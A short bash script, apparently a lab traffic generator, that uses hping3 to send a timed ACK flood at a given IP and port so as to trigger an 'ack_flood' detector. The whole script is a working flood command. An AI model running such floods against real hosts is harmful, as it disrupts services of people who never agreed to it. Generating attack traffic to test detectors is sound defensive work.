#!/bin/bash
# ACK flood — triggers ack_flood detector (high volume bare ACK to one endpoint)
TARGET="${1:-172.28.0.20}"
PORT="${2:-80}"
hping3 -A --flood -p "$PORT" "$TARGET" &
HPING_PID=$!
sleep "${3:-5}"
kill "$HPING_PID" 2>/dev/null
wait "$HPING_PID" 2>/dev/null
